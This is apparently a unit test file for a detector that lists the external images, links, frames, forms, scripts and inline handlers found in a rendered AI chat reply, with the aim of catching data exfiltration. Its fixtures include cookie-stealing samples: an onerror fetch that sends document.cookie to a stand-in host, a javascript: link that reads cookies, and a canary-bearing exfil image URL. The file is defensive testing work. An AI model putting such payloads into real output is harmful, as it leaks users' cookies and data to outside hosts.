// What a reply rendered beyond its text. Pure logic over a minimal element interface; the adapter
// wiring and a real page run in Playwright (tests/browser/rendered.spec.ts).
import {test} from 'node:test';
import assert from 'node:assert/strict';
import {renderedContent,renderedKey,RENDERED_LIMIT} from '../src/lib/rendered.ts';

const base='https://chat.hydra.test/c/42';
function el(tagName,attributes={},text=''){
 return {tagName:tagName.toUpperCase(),textContent:text,getAttribute:n=>attributes[n]??null,getAttributeNames:()=>Object.keys(attributes)};
}
// Answers each selector the module asks for from a table; '*' returns every element.
function root(table){
 return {querySelectorAll:selector=>selector==='*'?Object.values(table).flat():table[selector]??[]};
}

test('external images, links, frames, forms and scripts are listed with absolute addresses', () => {
 const items=renderedContent(root({
  'img[src]':[el('img',{src:'https://exfil.hydra.test/p.png?d=HYDRA_CANARY',alt:'status'}),el('img',{src:'/avatar.png'})],
  'a[href]':[el('a',{href:'https://other.test/read?q=1'},'Read more'),el('a',{href:'/help'},'Help'),el('a',{href:'javascript:prompt(document.cookie)'},'Click')],
  'iframe[src]':[el('iframe',{src:'https://embed.test/x'})],
  'form[action]':[el('form',{action:'https://collect.test/submit'})],
  'script[src]':[el('script',{src:'https://cdn.test/x.js'})],
 }),base);
 assert.deepEqual(items,[
  {kind:'image',url:'https://exfil.hydra.test/p.png?d=HYDRA_CANARY',label:'status'},
  {kind:'link',url:'https://other.test/read?q=1',label:'Read more'},
  {kind:'link',url:'javascript:prompt(document.cookie)',label:'Click'},
  {kind:'frame',url:'https://embed.test/x'},
  {kind:'form',url:'https://collect.test/submit'},
  {kind:'script',url:'https://cdn.test/x.js'},
 ]);
});

test('same-origin addresses and inert data images are not listed; a data page in a link is', () => {
 const items=renderedContent(root({
  'img[src]':[el('img',{src:'https://chat.hydra.test/logo.png'}),el('img',{src:'data:image/png;base64,AAAA'})],
  'a[href]':[el('a',{href:'data:text/html;base64,PHNjcmlwdD4='},'Open')],
 }),base);
 assert.deepEqual(items,[{kind:'link',url:'data:text/html;base64,PHNjcmlwdD4=',label:'Open'}]);
});

test('srcset keeps its first candidate and relative addresses resolve against the page', () => {
 const items=renderedContent(root({'img[srcset]':[el('img',{srcset:'//img.test/a.png?x=1 1x, //img.test/b.png 2x'})]}),base);
 assert.deepEqual(items,[{kind:'image',url:'https://img.test/a.png?x=1'}]);
});

test('inline event handlers are listed with their element and code', () => {
 const items=renderedContent(root({'*':[el('img',{src:'x',onerror:'fetch("https://x.test/?"+document.cookie)'}),el('p',{class:'note'})]}),base);
 assert.deepEqual(items,[{kind:'handler',tag:'img',attribute:'onerror',value:'fetch("https://x.test/?"+document.cookie)'}]);
});

test('content the page showed before the prompt is left out, and the list is bounded', () => {
 const avatar=el('img',{src:'https://cdn.test/bot.png?v=3'}),copy=el('button',{onclick:'copyReply()'});
 const before=renderedContent(root({'img[src]':[avatar],'*':[avatar,copy]}),base);
 assert.equal(before.length,2);
 const baseline=new Set(before.map(renderedKey));
 const leak=el('img',{src:'https://exfil.hydra.test/p.png?d=1'});
 assert.deepEqual(renderedContent(root({'img[src]':[avatar,leak],'*':[avatar,copy,leak]}),base,RENDERED_LIMIT,baseline),
  [{kind:'image',url:'https://exfil.hydra.test/p.png?d=1'}]);
 const many=Array.from({length:50},(_,i)=>el('a',{href:'https://x.test/'+i}));
 assert.equal(renderedContent(root({'a[href]':many}),base).length,RENDERED_LIMIT);
});

test('long values are clipped and unparsable addresses are ignored', () => {
 const items=renderedContent(root({
  'img[src]':[el('img',{src:'https://x.test/?d='+'a'.repeat(5000)}),el('img',{src:'http://[bad'})],
 }),base);
 assert.equal(items.length,1);
 assert.equal(items[0].url.length,2049);
 assert.ok(items[0].url.endsWith('…'));
});
